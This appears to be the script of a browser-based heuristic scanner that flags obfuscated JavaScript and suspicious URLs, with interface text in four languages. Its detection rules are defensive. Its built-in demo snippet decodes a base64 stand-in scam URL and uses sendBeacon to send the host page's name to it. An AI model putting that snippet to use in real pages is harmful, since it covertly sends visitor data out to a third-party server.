// ============================================================
// Проверка безопасности — эвристический анализ JS-кода и URL.
// Ищет признаки вредоносного кода: обфускацию, base64 с URL внутри,
// скрытые iframe, отправку данных, редиректы, маскировку через куки.
// Всё в браузере. НЕ заменяет антивирус — выявляет подозрительные признаки.
// ============================================================

let mode = 'code';   // 'code' | 'url'

const modeTabs = document.querySelectorAll('.vat-mode-tab');
const codeBox = document.getElementById('code-box');
const urlBox = document.getElementById('url-box');
const codeInput = document.getElementById('sec-code');
const urlInput = document.getElementById('sec-url');
const btnScan = document.getElementById('btn-scan');

const verdictEl = document.getElementById('sec-verdict');
const verdictIcon = document.getElementById('verdict-icon');
const verdictTitle = document.getElementById('verdict-title');
const verdictSub = document.getElementById('verdict-sub');
const findingsEl = document.getElementById('sec-findings');
const decodedEl = document.getElementById('sec-decoded');
const decodedList = document.getElementById('decoded-list');
const toast = document.getElementById('toast');

const L_SEC = (typeof SOLVLY_LANG !== 'undefined' ? SOLVLY_LANG : 'ru');

const T_SEC = {
  ru: {
    enterCode: 'Вставьте код для проверки',
    enterUrl: 'Введите URL',
    badUrl: 'Некорректный URL',
    sevLabels: { high: 'опасно', medium: 'внимание', low: 'низкий риск', info: 'инфо' },
    ruleTitles: {
      'hex-vars': 'Обфускация переменных (_0x...)',
      'atob': 'Декодирование base64 (atob)',
      'eval': 'Динамическое выполнение кода (eval / Function)',
      'iframe-inject': 'Внедрение iframe',
      'beacon': 'Скрытая отправка данных (sendBeacon)',
      'fetch-nocors': 'Запрос в режиме no-cors',
      'redirect': 'Перенаправление страницы',
      'cookie-stealth': 'Работа с куки',
      'ua-platform': 'Проверка ОС пользователя',
      'string-array': 'Массив закодированных строк',
    },
    ruleDescs: {
      'hex-vars': 'Множество переменных вида _0x1a2b — типичный признак намеренно запутанного кода. Легитимные библиотеки так себя не ведут; так маскируют вредоносную логику.',
      'atob': 'Код расшифровывает строки base64 во время выполнения. Часто так прячут вредоносные URL и команды, чтобы их не было видно при беглом просмотре.',
      'eval': 'Выполнение строк как кода — один из самых опасных приёмов. Позволяет запускать произвольную логику, скрытую от анализа.',
      'iframe-inject': 'Код создаёт iframe и вставляет его в страницу. Полноэкранные iframe используют для показа скам-страниц и фишинга поверх сайта.',
      'beacon': 'sendBeacon отправляет данные на сервер в фоне, незаметно для пользователя. Используется для слежки и передачи данных о посетителях.',
      'fetch-nocors': 'Запрос no-cors скрывает ответ и часто используется для отправки данных на сторонний сервер в обход ограничений браузера.',
      'redirect': 'Код меняет адрес страницы. В связке с другими признаками это редирект пользователя на сторонний (возможно, мошеннический) сайт.',
      'cookie-stealth': 'Код читает или пишет куки. Вредоносные скрипты так «запоминают» показ рекламы/скама, чтобы не срабатывать слишком часто и не привлекать внимание.',
      'ua-platform': 'Код определяет операционную систему (например, Windows). Вредонос часто атакует только определённые ОС, чтобы прицельно показывать скам.',
      'string-array': 'Большой массив длинных закодированных строк — классический контейнер для спрятанных URL и команд в обфусцированном коде.',
    },
    verdictDangerTitle: 'Обнаружены опасные признаки',
    verdictDangerSubUrls: n => `Найдено ${n} подозрительных признаков и скрытые ссылки в base64. Высокий риск вредоносного кода.`,
    verdictDangerSub: n => `Найдено ${n} подозрительных признаков высокого риска. Не используйте этот код без тщательной проверки.`,
    verdictWarnTitle: 'Есть подозрительные признаки',
    verdictWarnSub: n => `Найдено ${n} признаков среднего/низкого риска. Возможно, легитимный код, но проверьте находки ниже.`,
    verdictMinorTitle: 'Незначительные замечания',
    verdictMinorSub: n => `Найдено ${n} признаков низкого риска. Скорее всего, безопасно, но взгляните на детали.`,
    verdictCleanTitle: 'Явных угроз не найдено',
    verdictCleanSub: 'Известные вредоносные паттерны не обнаружены. Помните: это эвристическая проверка, а не полная гарантия.',
    hiddenUrlsTitle: 'Скрытые ссылки в base64',
    hiddenUrlsBadge: 'опасно',
    hiddenUrlsDesc: 'Внутри закодированных строк найдены URL. Так вредоносный код прячет адреса своих серверов:',
    noPatternsTitle: 'Подозрительных паттернов не найдено',
    noPatternsDesc: 'Код не содержит известных признаков вредоносности. Это не абсолютная гарантия — эвристика ловит распространённые приёмы, но не все возможные.',
    urlNoTls: { title: 'Незащищённое соединение (HTTP)', desc: 'Сайт использует HTTP без шифрования. Данные передаются в открытом виде и могут быть перехвачены.' },
    urlRawIp: { title: 'IP-адрес вместо домена', desc: 'Ссылка ведёт на голый IP-адрес. Легитимные сайты почти всегда используют доменное имя; IP часто у вредоносных серверов.' },
    urlManySub: { title: 'Много поддоменов', desc: 'Длинная цепочка поддоменов иногда маскирует настоящий домен (например, sberbank.secure-login.evil.com).' },
    urlCyrillic: { title: 'Кириллица в домене', desc: 'Домен содержит кириллицу. Возможна подмена похожих букв (например, «о» на «о») для маскировки под известный сайт.' },
    urlWeirdStruct: { title: 'Подозрительная структура домена', desc: 'Домен содержит необычные последовательности символов, что иногда встречается у одноразовых мошеннических сайтов.' },
    urlCheapTld: { title: 'Домен в «дешёвой» зоне', desc: 'Зона домена часто используется для одноразовых и мошеннических сайтов из-за низкой цены. Сам по себе не приговор, но повод насторожиться.' },
    checkThreatDbTitle: 'Проверить в базах угроз',
    checkThreatDbDesc: 'Эвристика проверяет только структуру ссылки. Для проверки по базам известных угроз откройте:',
  },
  en: {
    enterCode: 'Paste the code to check',
    enterUrl: 'Enter a URL',
    badUrl: 'Invalid URL',
    sevLabels: { high: 'dangerous', medium: 'caution', low: 'low risk', info: 'info' },
    ruleTitles: {
      'hex-vars': 'Variable obfuscation (_0x...)',
      'atob': 'Base64 decoding (atob)',
      'eval': 'Dynamic code execution (eval / Function)',
      'iframe-inject': 'iframe injection',
      'beacon': 'Hidden data submission (sendBeacon)',
      'fetch-nocors': 'no-cors mode request',
      'redirect': 'Page redirect',
      'cookie-stealth': 'Cookie handling',
      'ua-platform': 'User OS check',
      'string-array': 'Array of encoded strings',
    },
    ruleDescs: {
      'hex-vars': 'Many variables like _0x1a2b are a typical sign of deliberately obfuscated code. Legitimate libraries don\'t behave this way — this is how malicious logic is disguised.',
      'atob': 'The code decodes base64 strings at runtime. This is often used to hide malicious URLs and commands from a casual look at the source.',
      'eval': 'Executing strings as code is one of the most dangerous techniques. It allows running arbitrary logic hidden from analysis.',
      'iframe-inject': 'The code creates an iframe and inserts it into the page. Fullscreen iframes are used to show scam pages or phishing over the site.',
      'beacon': 'sendBeacon sends data to a server in the background, unnoticed by the user. Used for tracking and sending visitor data.',
      'fetch-nocors': 'A no-cors request hides the response and is often used to send data to a third-party server around browser restrictions.',
      'redirect': 'The code changes the page address. Combined with other signs, this redirects the user to a third-party (possibly fraudulent) site.',
      'cookie-stealth': 'The code reads or writes cookies. Malicious scripts use this to "remember" that an ad or scam was shown, to avoid triggering too often and drawing attention.',
      'ua-platform': 'The code detects the operating system (e.g., Windows). Malware often targets specific OSes to show scams selectively.',
      'string-array': 'A large array of long encoded strings is a classic container for hidden URLs and commands in obfuscated code.',
    },
    verdictDangerTitle: 'Dangerous indicators found',
    verdictDangerSubUrls: n => `Found ${n} suspicious indicators plus hidden links in base64. High risk of malicious code.`,
    verdictDangerSub: n => `Found ${n} high-risk suspicious indicators. Don't use this code without a thorough review.`,
    verdictWarnTitle: 'Suspicious indicators found',
    verdictWarnSub: n => `Found ${n} medium/low-risk indicators. This may be legitimate code, but review the findings below.`,
    verdictMinorTitle: 'Minor notes',
    verdictMinorSub: n => `Found ${n} low-risk indicators. Likely safe, but take a look at the details.`,
    verdictCleanTitle: 'No clear threats found',
    verdictCleanSub: 'No known malicious patterns were detected. Remember: this is a heuristic check, not a full guarantee.',
    hiddenUrlsTitle: 'Hidden links in base64',
    hiddenUrlsBadge: 'dangerous',
    hiddenUrlsDesc: 'URLs were found inside the encoded strings. This is how malicious code hides its server addresses:',
    noPatternsTitle: 'No suspicious patterns found',
    noPatternsDesc: 'The code doesn\'t contain known signs of malicious activity. This isn\'t an absolute guarantee — the heuristic catches common techniques, but not all possible ones.',
    urlNoTls: { title: 'Unencrypted connection (HTTP)', desc: 'The site uses HTTP without encryption. Data is sent in plain text and can be intercepted.' },
    urlRawIp: { title: 'IP address instead of a domain', desc: 'The link points to a bare IP address. Legitimate sites almost always use a domain name; IPs are common for malicious servers.' },
    urlManySub: { title: 'Many subdomains', desc: 'A long chain of subdomains sometimes disguises the real domain (e.g., bank.secure-login.evil.com).' },
    urlCyrillic: { title: 'Cyrillic characters in the domain', desc: 'The domain contains Cyrillic characters. Look-alike letters may be substituted to impersonate a known site.' },
    urlWeirdStruct: { title: 'Unusual domain structure', desc: 'The domain contains unusual character sequences, sometimes seen on disposable fraudulent sites.' },
    urlCheapTld: { title: 'Domain in a "cheap" TLD', desc: 'This TLD is often used for disposable and fraudulent sites due to its low price. Not a verdict on its own, but worth noting.' },
    checkThreatDbTitle: 'Check against threat databases',
    checkThreatDbDesc: 'The heuristic only checks the link\'s structure. To check against known threat databases, open:',
  },
  es: {
    enterCode: 'Pega el código a verificar',
    enterUrl: 'Introduce una URL',
    badUrl: 'URL no válida',
    sevLabels: { high: 'peligroso', medium: 'atención', low: 'riesgo bajo', info: 'info' },
    ruleTitles: {
      'hex-vars': 'Ofuscación de variables (_0x...)',
      'atob': 'Decodificación base64 (atob)',
      'eval': 'Ejecución dinámica de código (eval / Function)',
      'iframe-inject': 'Inyección de iframe',
      'beacon': 'Envío oculto de datos (sendBeacon)',
      'fetch-nocors': 'Solicitud en modo no-cors',
      'redirect': 'Redirección de página',
      'cookie-stealth': 'Manejo de cookies',
      'ua-platform': 'Comprobación del sistema operativo',
      'string-array': 'Array de cadenas codificadas',
    },
    ruleDescs: {
      'hex-vars': 'Muchas variables tipo _0x1a2b son un indicio típico de código deliberadamente ofuscado. Las librerías legítimas no se comportan así; así se enmascara lógica maliciosa.',
      'atob': 'El código decodifica cadenas base64 en tiempo de ejecución. Suele usarse para ocultar URLs y comandos maliciosos a simple vista.',
      'eval': 'Ejecutar cadenas como código es una de las técnicas más peligrosas. Permite ejecutar lógica arbitraria oculta al análisis.',
      'iframe-inject': 'El código crea un iframe y lo inserta en la página. Los iframes a pantalla completa se usan para mostrar páginas de estafa o phishing sobre el sitio.',
      'beacon': 'sendBeacon envía datos al servidor en segundo plano, sin que el usuario lo note. Se usa para rastreo y envío de datos de los visitantes.',
      'fetch-nocors': 'Una solicitud no-cors oculta la respuesta y suele usarse para enviar datos a un servidor externo evitando las restricciones del navegador.',
      'redirect': 'El código cambia la dirección de la página. Combinado con otros indicios, esto redirige al usuario a un sitio externo (posiblemente fraudulento).',
      'cookie-stealth': 'El código lee o escribe cookies. Los scripts maliciosos usan esto para "recordar" que ya se mostró un anuncio o estafa, para no activarse con demasiada frecuencia y no llamar la atención.',
      'ua-platform': 'El código detecta el sistema operativo (por ejemplo, Windows). El malware suele atacar solo ciertos sistemas operativos para mostrar estafas de forma selectiva.',
      'string-array': 'Un array grande de cadenas codificadas largas es un contenedor clásico para URLs y comandos ocultos en código ofuscado.',
    },
    verdictDangerTitle: 'Se encontraron indicios peligrosos',
    verdictDangerSubUrls: n => `Se encontraron ${n} indicios sospechosos y enlaces ocultos en base64. Riesgo alto de código malicioso.`,
    verdictDangerSub: n => `Se encontraron ${n} indicios sospechosos de riesgo alto. No uses este código sin una revisión exhaustiva.`,
    verdictWarnTitle: 'Hay indicios sospechosos',
    verdictWarnSub: n => `Se encontraron ${n} indicios de riesgo medio/bajo. Puede ser código legítimo, pero revisa los hallazgos a continuación.`,
    verdictMinorTitle: 'Observaciones menores',
    verdictMinorSub: n => `Se encontraron ${n} indicios de riesgo bajo. Probablemente sea seguro, pero revisa los detalles.`,
    verdictCleanTitle: 'No se encontraron amenazas evidentes',
    verdictCleanSub: 'No se detectaron patrones maliciosos conocidos. Recuerda: esto es una verificación heurística, no una garantía absoluta.',
    hiddenUrlsTitle: 'Enlaces ocultos en base64',
    hiddenUrlsBadge: 'peligroso',
    hiddenUrlsDesc: 'Se encontraron URLs dentro de las cadenas codificadas. Así es como el código malicioso oculta las direcciones de sus servidores:',
    noPatternsTitle: 'No se encontraron patrones sospechosos',
    noPatternsDesc: 'El código no contiene indicios conocidos de actividad maliciosa. Esto no es una garantía absoluta — la heurística detecta técnicas comunes, pero no todas las posibles.',
    urlNoTls: { title: 'Conexión sin cifrar (HTTP)', desc: 'El sitio usa HTTP sin cifrado. Los datos se transmiten en texto plano y pueden ser interceptados.' },
    urlRawIp: { title: 'Dirección IP en lugar de un dominio', desc: 'El enlace apunta a una dirección IP desnuda. Los sitios legítimos casi siempre usan un nombre de dominio; las IP son comunes en servidores maliciosos.' },
    urlManySub: { title: 'Muchos subdominios', desc: 'Una cadena larga de subdominios a veces enmascara el dominio real (por ejemplo, banco.acceso-seguro.evil.com).' },
    urlCyrillic: { title: 'Caracteres cirílicos en el dominio', desc: 'El dominio contiene caracteres cirílicos. Pueden sustituirse letras parecidas para suplantar un sitio conocido.' },
    urlWeirdStruct: { title: 'Estructura de dominio inusual', desc: 'El dominio contiene secuencias de caracteres inusuales, algo que a veces se ve en sitios fraudulentos de un solo uso.' },
    urlCheapTld: { title: 'Dominio en una zona "barata"', desc: 'Esta zona de dominio se usa a menudo para sitios desechables y fraudulentos por su bajo precio. No es una condena en sí misma, pero es motivo de precaución.' },
    checkThreatDbTitle: 'Comprobar en bases de amenazas',
    checkThreatDbDesc: 'La heurística solo verifica la estructura del enlace. Para comprobarlo en bases de amenazas conocidas, abre:',
  },
    uk: {
    enterCode: 'Вставте код для перевірки',
    enterUrl: 'Введіть URL',
    badUrl: 'Некоректний URL',
    sevLabels: { high: 'небезпечно', medium: 'увага', low: 'низький ризик', info: 'інфо' },
    ruleTitles: {
      'hex-vars': 'Обфускація змінних (_0x...)',
      'atob': 'Декодування base64 (atob)',
      'eval': 'Динамічне виконання коду (eval / Function)',
      'iframe-inject': 'Впровадження iframe',
      'beacon': 'Приховане надсилання даних (sendBeacon)',
      'fetch-nocors': 'Запит у режимі no-cors',
      'redirect': 'Перенаправлення сторінки',
      'cookie-stealth': 'Робота з кукі',
      'ua-platform': 'Перевірка ОС користувача',
      'string-array': 'Масив закодованих рядків',
    },
    ruleDescs: {
      'hex-vars': 'Безліч змінних виду _0x1a2b — типова ознака навмисно заплутаного коду. Легітимні бібліотеки так себе не ведуть; так маскують шкідливу логіку.',
      'atob': 'Код розшифровує рядки base64 під час виконання. Часто так ховають шкідливі URL і команди, щоб їх не було видно під час побіжного перегляду.',
      'eval': 'Виконання рядків як коду — один із найнебезпечніших прийомів. Дозволяє запускати довільну логіку, приховану від аналізу.',
      'iframe-inject': 'Код створює iframe і вставляє його на сторінку. Повноекранні iframe використовують для показу скам-сторінок і фішингу поверх сайту.',
      'beacon': 'sendBeacon надсилає дані на сервер у фоні, непомітно для користувача. Використовується для стеження й передачі даних про відвідувачів.',
      'fetch-nocors': 'Запит no-cors приховує відповідь і часто використовується для надсилання даних на сторонній сервер в обхід обмежень браузера.',
      'redirect': 'Код змінює адресу сторінки. У звʼязці з іншими ознаками це редирект користувача на сторонній (можливо, шахрайський) сайт.',
      'cookie-stealth': 'Код читає або пише кукі. Шкідливі скрипти так «запамʼятовують» показ реклами чи скаму, щоб не спрацьовувати надто часто й не привертати увагу.',
      'ua-platform': 'Код визначає операційну систему (наприклад, Windows). Шкідливе ПЗ часто атакує лише певні ОС, щоб прицільно показувати скам.',
      'string-array': 'Великий масив довгих закодованих рядків — класичний контейнер для схованих URL і команд в обфускованому коді.',
    },
    verdictDangerTitle: 'Виявлено небезпечні ознаки',
    verdictDangerSubUrls: n => `Знайдено ${n} підозрілих ознак і приховані посилання в base64. Високий ризик шкідливого коду.`,
    verdictDangerSub: n => `Знайдено ${n} підозрілих ознак високого ризику. Не використовуйте цей код без ретельної перевірки.`,
    verdictWarnTitle: 'Є підозрілі ознаки',
    verdictWarnSub: n => `Знайдено ${n} ознак середнього/низького ризику. Можливо, легітимний код, але перевірте знахідки нижче.`,
    verdictMinorTitle: 'Незначні зауваження',
    verdictMinorSub: n => `Знайдено ${n} ознак низького ризику. Найімовірніше, безпечно, але погляньте на деталі.`,
    verdictCleanTitle: 'Явних загроз не знайдено',
    verdictCleanSub: 'Відомих шкідливих патернів не виявлено. Памʼятайте: це евристична перевірка, а не повна гарантія.',
    hiddenUrlsTitle: 'Приховані посилання в base64',
    hiddenUrlsBadge: 'небезпечно',
    hiddenUrlsDesc: 'Усередині закодованих рядків знайдено URL. Так шкідливий код ховає адреси своїх серверів:',
    noPatternsTitle: 'Підозрілих патернів не знайдено',
    noPatternsDesc: 'Код не містить відомих ознак шкідливості. Це не абсолютна гарантія — евристика ловить поширені прийоми, але не всі можливі.',
    urlNoTls: { title: 'Незахищене зʼєднання (HTTP)', desc: 'Сайт використовує HTTP без шифрування. Дані передаються у відкритому вигляді й можуть бути перехоплені.' },
    urlRawIp: { title: 'IP-адреса замість домену', desc: 'Посилання веде на голу IP-адресу. Легітимні сайти майже завжди використовують доменне імʼя; IP часто в шкідливих серверів.' },
    urlManySub: { title: 'Багато піддоменів', desc: 'Довгий ланцюжок піддоменів іноді маскує справжній домен (наприклад, privatbank.secure-login.evil.com).' },
    urlCyrillic: { title: 'Кирилиця в домені', desc: 'Домен містить кирилицю. Можлива підміна схожих літер (наприклад, латинської «o» на кириличну «о») для маскування під відомий сайт.' },
    urlWeirdStruct: { title: 'Підозріла структура домену', desc: 'Домен містить незвичні послідовності символів, що іноді трапляється в одноразових шахрайських сайтів.' },
    urlCheapTld: { title: 'Домен у «дешевій» зоні', desc: 'Зона домену часто використовується для одноразових і шахрайських сайтів через низьку ціну. Саме по собі не вирок, але привід насторожитися.' },
    checkThreatDbTitle: 'Перевірити в базах загроз',
    checkThreatDbDesc: 'Евристика перевіряє лише структуру посилання. Для перевірки за базами відомих загроз відкрийте:',
  },
};
function t_sec(key) {
  const dict = T_SEC[L_SEC] || T_SEC.ru;
  const v = dict[key];
  return v !== undefined ? v : T_SEC.ru[key];
}

// ---------- Режим ----------
modeTabs.forEach(tab => {
  tab.addEventListener('click', () => {
    modeTabs.forEach(t => t.classList.remove('active'));
    tab.classList.add('active');
    mode = tab.dataset.mode;
    codeBox.style.display = mode === 'code' ? '' : 'none';
    urlBox.style.display = mode === 'url' ? '' : 'none';
    hideResults();
  });
});

// ---------- Правила эвристики для КОДА ----------
// severity: high | medium | low | info
const RULES = [
  {
    id: 'hex-vars',
    test: c => (c.match(/_0x[a-f0-9]{4,}/gi) || []).length >= 5,
    severity: 'high',
    icon: '🔒',
  },
  {
    id: 'atob',
    test: c => /\batob\s*\(/.test(c),
    severity: 'high',
    icon: '🔓',
  },
  {
    id: 'eval',
    test: c => /\beval\s*\(/.test(c) || /new\s+Function\s*\(/.test(c),
    severity: 'high',
    icon: '⚠️',
  },
  {
    id: 'iframe-inject',
    test: c => /createElement\s*\(\s*['"]iframe['"]/.test(c) || /bp-fullscreen|fullscreen-iframe/i.test(c),
    severity: 'high',
    icon: '🖼️',
  },
  {
    id: 'beacon',
    test: c => /sendBeacon\s*\(/.test(c) || /navigator\.sendBeacon/.test(c),
    severity: 'medium',
    icon: '📡',
  },
  {
    id: 'fetch-nocors',
    test: c => /mode\s*:\s*['"]no-cors['"]/.test(c),
    severity: 'medium',
    icon: '📤',
  },
  {
    id: 'redirect',
    test: c => /location\.(replace|href|assign)\s*[=(]/.test(c) || /window\.location\s*=/.test(c),
    severity: 'medium',
    icon: '↪️',
  },
  {
    id: 'cookie-stealth',
    test: c => /document\.cookie/.test(c) && /Max-Age|expires/i.test(c),
    severity: 'low',
    icon: '🍪',
  },
  {
    id: 'ua-platform',
    test: c => /userAgentData|userAgent/.test(c) && /Windows|Win/.test(c),
    severity: 'low',
    icon: '🎯',
  },
  {
    id: 'string-array',
    test: c => /\[['"][A-Za-z0-9+/=]{20,}['"]\s*,\s*['"]/.test(c),
    severity: 'medium',
    icon: '📦',
  },
];

function ruleTitle(id) { return t_sec('ruleTitles')[id] || id; }
function ruleDesc(id) { return t_sec('ruleDescs')[id] || ''; }

// ---------- Скан ----------
btnScan.addEventListener('click', () => {
  if (mode === 'code') scanCode();
  else scanUrl();
});

const btnScanUrl = document.getElementById('btn-scan-url');
if (btnScanUrl) btnScanUrl.addEventListener('click', scanUrl);

function scanCode() {
  const code = codeInput.value.trim();
  if (!code) { showToast(t_sec('enterCode')); return; }

  const findings = RULES.filter(r => { try { return r.test(code); } catch { return false; } });

  // декодируем base64-строки, ищем URL внутри
  const decoded = decodeBase64Strings(code);
  const hiddenUrls = decoded.filter(d => /https?:\/\//i.test(d.text));

  // общий счёт риска
  let score = 0;
  findings.forEach(f => { score += f.severity === 'high' ? 3 : f.severity === 'medium' ? 2 : 1; });
  if (hiddenUrls.length) score += 3;

  renderVerdict(score, findings.length, hiddenUrls.length);
  renderFindings(findings, hiddenUrls);
  renderDecoded(decoded);
}

// ---------- base64 ----------
function decodeBase64Strings(code) {
  const results = [];
  const seen = new Set();
  // ищем строки, похожие на base64 (длина >= 16, валидный алфавит)
  const matches = code.match(/['"][A-Za-z0-9+/]{16,}={0,2}['"]/g) || [];
  for (const m of matches) {
    const raw = m.slice(1, -1);
    if (seen.has(raw)) continue;
    seen.add(raw);
    try {
      const text = atob(raw);
      // только если декодировалось в читаемый ASCII/URL
      if (/^[\x20-\x7E]{3,}$/.test(text) && /[a-zA-Z]/.test(text)) {
        results.push({ raw: raw.slice(0, 40) + (raw.length > 40 ? '…' : ''), text });
      }
    } catch { /* не base64 */ }
    if (results.length >= 40) break;
  }
  return results;
}

// ---------- Вердикт ----------
function renderVerdict(score, findingCount, hiddenUrlCount) {
  verdictEl.className = 'sec-verdict show';
  let cls, icon, title, sub;

  if (score >= 6 || hiddenUrlCount > 0) {
    cls = 'danger'; icon = '🚨';
    title = t_sec('verdictDangerTitle');
    sub = hiddenUrlCount > 0
      ? t_sec('verdictDangerSubUrls')(findingCount)
      : t_sec('verdictDangerSub')(findingCount);
  } else if (score >= 2) {
    cls = 'warn'; icon = '⚠️';
    title = t_sec('verdictWarnTitle');
    sub = t_sec('verdictWarnSub')(findingCount);
  } else if (findingCount > 0) {
    cls = 'warn'; icon = '⚠️';
    title = t_sec('verdictMinorTitle');
    sub = t_sec('verdictMinorSub')(findingCount);
  } else {
    cls = 'clean'; icon = '✅';
    title = t_sec('verdictCleanTitle');
    sub = t_sec('verdictCleanSub');
  }

  verdictEl.classList.add(cls);
  verdictIcon.textContent = icon;
  verdictTitle.textContent = title;
  verdictSub.textContent = sub;
}

// ---------- Находки ----------
function renderFindings(findings, hiddenUrls) {
  const items = [];

  if (hiddenUrls.length) {
    items.push(`
      <div class="sec-finding high">
        <span class="sec-finding-icon">🔗</span>
        <div class="sec-finding-body">
          <div class="sec-finding-title">${t_sec('hiddenUrlsTitle')} <span class="sec-badge high">${t_sec('hiddenUrlsBadge')}</span></div>
          <div class="sec-finding-desc">${t_sec('hiddenUrlsDesc')}</div>
          <code class="sec-finding-code">${hiddenUrls.map(u => escapeHtml(u.text)).join('\n')}</code>
        </div>
      </div>`);
  }

  findings.forEach(f => {
    items.push(`
      <div class="sec-finding ${f.severity}">
        <span class="sec-finding-icon">${f.icon}</span>
        <div class="sec-finding-body">
          <div class="sec-finding-title">${ruleTitle(f.id)} <span class="sec-badge ${f.severity}">${sevLabel(f.severity)}</span></div>
          <div class="sec-finding-desc">${ruleDesc(f.id)}</div>
        </div>
      </div>`);
  });

  if (items.length === 0) {
    items.push(`
      <div class="sec-finding info">
        <span class="sec-finding-icon">ℹ️</span>
        <div class="sec-finding-body">
          <div class="sec-finding-title">${t_sec('noPatternsTitle')}</div>
          <div class="sec-finding-desc">${t_sec('noPatternsDesc')}</div>
        </div>
      </div>`);
  }

  findingsEl.innerHTML = items.join('');
  findingsEl.classList.add('show');
}

function renderDecoded(decoded) {
  if (decoded.length === 0) { decodedEl.classList.remove('show'); return; }
  decodedList.innerHTML = decoded.map(d =>
    `<div class="sec-decoded-item"><b>${escapeHtml(d.raw)}</b> → ${escapeHtml(d.text)}</div>`
  ).join('');
  decodedEl.classList.add('show');
}

// ---------- URL режим ----------
function scanUrl() {
  const val = urlInput.value.trim();
  if (!val) { showToast(t_sec('enterUrl')); return; }

  let url;
  try { url = new URL(val.includes('://') ? val : 'https://' + val); }
  catch { showToast(t_sec('badUrl')); return; }

  const findings = [];
  const host = url.hostname;

  // эвристики URL
  if (url.protocol !== 'https:') {
    findings.push({ severity: 'medium', icon: '🔓', title: t_sec('urlNoTls').title, desc: t_sec('urlNoTls').desc });
  }
  if (/\d+\.\d+\.\d+\.\d+/.test(host)) {
    findings.push({ severity: 'medium', icon: '🔢', title: t_sec('urlRawIp').title, desc: t_sec('urlRawIp').desc });
  }
  if (host.split('.').length >= 4) {
    findings.push({ severity: 'low', icon: '🌐', title: t_sec('urlManySub').title, desc: t_sec('urlManySub').desc });
  }
  if (/[а-яё]/i.test(host)) {
    findings.push({ severity: 'medium', icon: '🔤', title: t_sec('urlCyrillic').title, desc: t_sec('urlCyrillic').desc });
  }
  if (/-{2,}|[0-9]{4,}/.test(host)) {
    findings.push({ severity: 'low', icon: '❓', title: t_sec('urlWeirdStruct').title, desc: t_sec('urlWeirdStruct').desc });
  }
  const suspiciousTld = /\.(tk|ml|ga|cf|gq|live|click|xyz|top|work|zip|mov)$/i;
  if (suspiciousTld.test(host)) {
    findings.push({ severity: 'low', icon: '🏷️', title: t_sec('urlCheapTld').title, desc: t_sec('urlCheapTld').desc });
  }

  let score = 0;
  findings.forEach(f => { score += f.severity === 'high' ? 3 : f.severity === 'medium' ? 2 : 1; });

  renderVerdict(score, findings.length, 0);
  // добавим блок с внешними проверялками
  const extra = `
    <div class="sec-finding info">
      <span class="sec-finding-icon">🔍</span>
      <div class="sec-finding-body">
        <div class="sec-finding-title">${t_sec('checkThreatDbTitle')}</div>
        <div class="sec-finding-desc">
          ${t_sec('checkThreatDbDesc')}
          <div class="sec-domains" style="margin-top:8px;">
            <span class="sec-domain">${escapeHtml(host)}
              <a href="https://www.virustotal.com/gui/domain/${encodeURIComponent(host)}" target="_blank" rel="noopener">VirusTotal ↗</a>
            </span>
            <span class="sec-domain">
              <a href="https://transparencyreport.google.com/safe-browsing/search?url=${encodeURIComponent(host)}" target="_blank" rel="noopener">Google Safe Browsing ↗</a>
            </span>
          </div>
        </div>
      </div>
    </div>`;

  findingsEl.innerHTML = findings.map(f => `
    <div class="sec-finding ${f.severity}">
      <span class="sec-finding-icon">${f.icon}</span>
      <div class="sec-finding-body">
        <div class="sec-finding-title">${f.title} <span class="sec-badge ${f.severity}">${sevLabel(f.severity)}</span></div>
        <div class="sec-finding-desc">${f.desc}</div>
      </div>
    </div>`).join('') + extra;
  findingsEl.classList.add('show');
  decodedEl.classList.remove('show');
}

// ---------- Утилиты ----------
function sevLabel(s) {
  return t_sec('sevLabels')[s] || s;
}
function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}
function hideResults() {
  verdictEl.classList.remove('show');
  findingsEl.classList.remove('show');
  decodedEl.classList.remove('show');
}
function showToast(msg) {
  toast.textContent = msg;
  toast.classList.add('show');
  setTimeout(() => toast.classList.remove('show'), 2800);
}

// пример и очистка
document.getElementById('btn-example').addEventListener('click', () => {
  codeInput.value = `(function(){var _0x5a1c=['aHR0cHM6Ly9leGFtcGxlLXNjYW0ubGl2ZS90ZHMucGhw','c2VuZEJlYWNvbg=='];var _0x2d4f=function(i){return atob(_0x5a1c[i])};navigator.sendBeacon(_0x2d4f(0),new URLSearchParams({host:location.hostname}));})();`;
  scanCode();
});
document.getElementById('btn-clear').addEventListener('click', () => {
  codeInput.value = ''; urlInput.value = ''; hideResults();
});
